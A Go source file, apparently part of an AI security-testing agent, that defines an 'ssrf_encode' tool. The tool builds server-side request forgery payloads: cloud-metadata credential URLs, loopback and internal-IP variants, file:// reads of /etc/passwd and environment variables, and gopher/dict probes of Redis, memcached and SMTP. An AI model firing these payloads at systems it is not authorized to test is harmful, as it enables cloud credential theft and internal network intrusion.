package agent

import (
	"context"
	"encoding/json"
	"fmt"
	"net/url"
	"strconv"
	"strings"

	actool "github.com/Autumn-27/norma/tool"
)

// ssrfPayloadType is the closed set of payload families ssrf_encode builds.
// Each family targets a different server-side fetch mechanism; the values are
// candidates, not proof that the target is vulnerable.
const (
	ssrfCloudMetadata = "cloud_metadata"
	ssrfLocalhost     = "localhost"
	ssrfFile          = "file"
	ssrfGopher        = "gopher"
	ssrfDict          = "dict"
	ssrfInternalIP    = "internal_ip"
)

var ssrfPayloadTypes = []string{
	ssrfCloudMetadata, ssrfLocalhost, ssrfFile, ssrfGopher, ssrfDict, ssrfInternalIP,
}

// ssrfCandidate is one constructed payload. It never carries a response: the
// tool performs no network request.
type ssrfCandidate struct {
	ID          string
	Value       string
	Signals     []string
	Headers     map[string]string
	ExpectsOAST bool
	TimeDeltaMS int
	Note        string
}

// ssrfEncode builds SSRF payloads for one target parameter. Construction is
// entirely local: the returned URLs are for a later http_request /
// business_probe call that performs the real egress check.
func (t *ToolSet) ssrfEncode() actool.CoreTool {
	return readTool("ssrf_encode",
		"为 SSRF验证构造候选载荷：输入目标入口 URL与参数名，输出可直接交给 http_request/business_probe的完整 URL、请求体片段和每类载荷的预期判定信号（响应特征、回调地址、时间差）。覆盖云元数据（169.254.169.254、metadata.google.internal、100.100.100.200）、回环地址变形、内网段、file://、gopher://与 dict://。纯本地构造，不发起任何网络请求；载荷本身不证明漏洞成立，需要 http_request或 business_probe实际请求并由响应差异或 oast_poll回连验证。",
		obj(map[string]any{
			"target":           str("存在 SSRF的入口 URL，必须以 http://或 https://开头；工具只把载荷拼进它的查询参数，不请求它"),
			"param":            str("承载载荷的参数名，默认 url"),
			"payload":          map[string]any{"type": "string", "enum": ssrfPayloadTypes, "description": "载荷类型：cloud_metadata/localhost/file/gopher/dict/internal_ip"},
			"oast_callback":    str("可选：oast_generate返回的 HTTP callback_url；提供后回环与内网载荷会附带带外判定信号"),
			"encoded_variants": map[string]any{"type": "boolean", "default": true, "description": "是否同时给出 URL编码与双重编码变体，默认 true"},
		}, "target", "payload"),
		func(_ context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				Target          string `json:"target"`
				Param           string `json:"param"`
				Payload         string `json:"payload"`
				OASTCallback    string `json:"oast_callback"`
				EncodedVariants *bool  `json:"encoded_variants"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("ssrf_encode参数不是合法 JSON：" + err.Error()), nil
			}
			target, err := parseHTTPURL(strings.TrimSpace(a.Target))
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			param := strings.TrimSpace(a.Param)
			if param == "" {
				param = "url"
			}
			payload := strings.ToLower(strings.TrimSpace(a.Payload))
			if payload == "" {
				return actool.Errorf("payload必填：cloud_metadata、localhost、file、gopher、dict或 internal_ip"), nil
			}
			candidates := buildSSRFCandidates(payload, strings.TrimSpace(a.OASTCallback))
			if len(candidates) == 0 {
				return actool.Errorf(fmt.Sprintf("未知载荷类型 %q；可用 cloud_metadata/localhost/file/gopher/dict/internal_ip", payload)), nil
			}
			includeEncoded := true
			if a.EncodedVariants != nil {
				includeEncoded = *a.EncodedVariants
			}
			out := make([]map[string]any, 0, len(candidates)*2)
			for _, candidate := range candidates {
				variants := []struct {
					label string
					value string
				}{{"plain", candidate.Value}}
				if includeEncoded {
					variants = append(variants,
						struct {
							label string
							value string
						}{"url_encoded", url.QueryEscape(candidate.Value)},
						struct {
							label string
							value string
						}{"double_encoded", url.QueryEscape(url.QueryEscape(candidate.Value))},
					)
				}
				for _, variant := range variants {
					item := map[string]any{
						"id":               candidate.ID + "-" + variant.label,
						"payload_type":     payload,
						"param":            param,
						"value":            variant.value,
						"url":              ssrfURLWithParam(target, param, variant.value),
						"method":           "GET",
						"expected_signals": candidate.Signals,
					}
					if candidate.TimeDeltaMS > 0 {
						item["time_delta_ms"] = candidate.TimeDeltaMS
					}
					if candidate.ExpectsOAST {
						item["callback_expected"] = true
					}
					if len(candidate.Headers) > 0 {
						item["suggested_headers"] = candidate.Headers
					}
					if candidate.Note != "" {
						item["note"] = candidate.Note
					}
					body := map[string]any{
						"json": jsonObjectWithParam(param, variant.value),
						"form": param + "=" + url.QueryEscape(variant.value),
					}
					item["request_body_variants"] = body
					out = append(out, item)
				}
			}
			return jsonResult(map[string]any{
				"dimension":     DimensionSSRF,
				"target":        target.String(),
				"param":         param,
				"payload_type":  payload,
				"payloads":      out,
				"count":         len(out),
				"boundary":      "纯本地构造，未向任何地址发起请求；载荷本身不证明漏洞成立",
				"verification":  "用 http_request或 business_probe实际请求同一入口，比较基线与载荷响应的状态码、正文特征、响应时间，并用 oast_poll检查回连",
				"evidence_hint": "把 http_request的 artifact引用、响应差异和 oast:<id>回连作为 record_fact/report_finding的证据",
			})
		})
}

// buildSSRFCandidates returns the payload family for one type. Fixed addresses
// are intentional: the operator substitutes an in-scope internal host, so this
// tool's arguments never become an outbound destination.
func buildSSRFCandidates(payload, oastCallback string) []ssrfCandidate {
	var out []ssrfCandidate
	add := func(id, value string, signals []string, note string) {
		out = append(out, ssrfCandidate{ID: id, Value: value, Signals: signals, Note: note})
	}
	switch payload {
	case ssrfCloudMetadata:
		add("aws-iam", "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
			[]string{"响应包含 AccessKeyId、SecretAccessKey、Token或 Code", "HTTP200且正文是元数据纯文本"}, "")
		add("aws-imdsv2-token", "http://169.254.169.254/latest/api/token",
			[]string{"HTTP200且正文是长令牌", "需要 PUT方法且请求头 X-aws-ec2-metadata-token-ttl-seconds，GET返回405也说明 IMDSv2存在"},
			"IMDSv2需要 PUT；http_request可显式指定 method=PUT并带上建议请求头")
		add("gcp-token", "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
			[]string{"响应包含 access_token、expires_in或 token_type", "缺少 Metadata-Flavor: Google时返回403，说明元数据服务存在"},
			"GCP要求请求头 Metadata-Flavor: Google；把 suggested_headers一并传给 http_request")
		add("aliyun-ram", "http://100.100.100.200/latest/meta-data/ram/security-credentials/",
			[]string{"响应包含 AccessKeyId、AccessKeySecret或 SecurityToken", "HTTP200且正文是角色名或 JSON"}, "")
		add("azure-instance", "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
			[]string{"响应包含 compute、vmId、subscriptionId", "缺少 Metadata:true时返回400，说明元数据服务存在"},
			"Azure要求请求头 Metadata: true")
		out[len(out)-1].Headers = map[string]string{"Metadata": "true"}
		for i := range out {
			if out[i].ID == "gcp-token" {
				out[i].Headers = map[string]string{"Metadata-Flavor": "Google"}
			}
		}
	case ssrfLocalhost:
		for _, item := range []struct{ id, value string }{
			{"loopback", "http://127.0.0.1/"},
			{"localhost", "http://localhost/"},
			{"ipv6-loopback", "http://[::1]/"},
			{"short-loopback", "http://127.1/"},
			{"decimal-loopback", "http://2130706433/"},
			{"hex-loopback", "http://0x7f000001/"},
			{"wildcard", "http://0.0.0.0/"},
		} {
			add(item.id, item.value,
				[]string{"与基线不同的状态码或正文（管理面板、默认页、服务 Banner）", "连接成功但目标侧返回自身服务响应"},
				"需要在同一入口与基线对照；仅靠2xx不能判定")
		}
	case ssrfFile:
		add("etc-passwd", "file:///etc/passwd", []string{"响应包含 root:x:0:0或 /bin/bash", "正文是 /etc/passwd格式"}, "")
		add("proc-environ", "file:///proc/self/environ", []string{"响应包含环境变量键值（PATH=、HOME=）"}, "")
		add("windows-ini", "file:///c:/windows/win.ini", []string{"响应包含 [fonts]或 [extensions]"}, "")
		add("windows-hosts", "file:///c:/windows/system32/drivers/etc/hosts", []string{"响应包含 localhost或 # Copyright"}, "")
	case ssrfGopher:
		redisInfo := gopherRedisCommand("INFO")
		redisConfig := gopherRedisCommand("CONFIG", "GET", "dir")
		add("redis-info", "gopher://127.0.0.1:6379/_"+gopherEscape(redisInfo),
			[]string{"响应或带外记录出现 redis_version、# Server", "时间差：命令被解析后连接可能保持"},
			"需要目标使用 gopher客户端；URL中的 %0d%0a已编码")
		add("redis-config-get", "gopher://127.0.0.1:6379/_"+gopherEscape(redisConfig),
			[]string{"响应或带外记录出现 dir、/var/lib/redis", "对 CONFIG的拒绝也说明 Redis可交互"},
			"只读命令，不修改目标配置")
		add("http-internal", "gopher://127.0.0.1:80/_"+gopherEscape("GET / HTTP/1.1\r\nHost:127.0.0.1\r\nConnection: close\r\n\r\n"),
			[]string{"响应包含 HTTP/1.1、Server或内部页面标题", "与基线响应的长度和用时不同"}, "")
	case ssrfDict:
		add("redis-info", "dict://127.0.0.1:6379/info", []string{"响应包含 redis_version或 +OK", "连接成功且返回 Redis响应"}, "")
		add("memcached-stats", "dict://127.0.0.1:11211/stats", []string{"响应包含 STAT pid、STAT version", "正文是 memcached stats格式"}, "")
		add("smtp-banner", "dict://127.0.0.1:25/", []string{"响应包含220或 SMTP Banner"}, "")
	case ssrfInternalIP:
		for _, item := range []struct{ id, value string }{
			{"rfc1918-10", "http://10.0.0.1/"},
			{"rfc1918-192", "http://192.168.1.1/"},
			{"rfc1918-172", "http://172.16.0.1/"},
			{"link-local", "http://169.254.1.1/"},
			{"common-proxy", "http://10.0.0.1:8080/"},
			{"common-db", "http://10.0.0.1:6379/"},
		} {
			add(item.id, item.value,
				[]string{"与公网基线不同的状态码、正文、响应头或连接时间", "时间差：公网目标快速返回、内网目标超时或慢响应"},
				"10.0.0.1等地址是占位示例；发送前替换为本次授权范围内的真实内网地址")
		}
	}
	if strings.TrimSpace(oastCallback) != "" {
		for i := range out {
			if out[i].ID == "redis-info" || out[i].ID == "redis-config-get" || out[i].ID == "http-internal" ||
				out[i].ID == "loopback" || out[i].ID == "localhost" || out[i].ID == "rfc1918-10" {
				out[i].ExpectsOAST = true
				out[i].Signals = append(out[i].Signals, "OAST回调："+strings.TrimSpace(oastCallback))
			}
		}
	}
	for i := range out {
		if out[i].ID == "redis-info" || out[i].ID == "redis-config-get" || out[i].ID == "smtp-banner" {
			out[i].TimeDeltaMS = 1500
		}
	}
	return out
}

func ssrfURLWithParam(target *url.URL, param, value string) string {
	clone := *target
	query := clone.Query()
	query.Set(param, value)
	clone.RawQuery = query.Encode()
	return clone.String()
}

func jsonObjectWithParam(param, value string) string {
	raw, _ := json.Marshal(map[string]string{param: value})
	return string(raw)
}

// gopherRedisCommand renders a RESP array for a read-only Redis command.
func gopherRedisCommand(args ...string) string {
	var b strings.Builder
	b.WriteString("*")
	b.WriteString(strconv.Itoa(len(args)))
	b.WriteString("\r\n")
	for _, arg := range args {
		b.WriteString("$")
		b.WriteString(strconv.Itoa(len(arg)))
		b.WriteString("\r\n")
		b.WriteString(arg)
		b.WriteString("\r\n")
	}
	return b.String()
}

// gopherEscape percent-encodes every byte that could terminate or reparse the
// gopher URL. Letters, digits and the RFC3986 unreserved set stay literal.
func gopherEscape(raw string) string {
	var b strings.Builder
	for i := range len(raw) {
		c := raw[i]
		if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') ||
			c == '-' || c == '.' || c == '_' || c == '~' {
			b.WriteByte(c)
			continue
		}
		fmt.Fprintf(&b, "%%%02X", c)
	}
	return b.String()
}
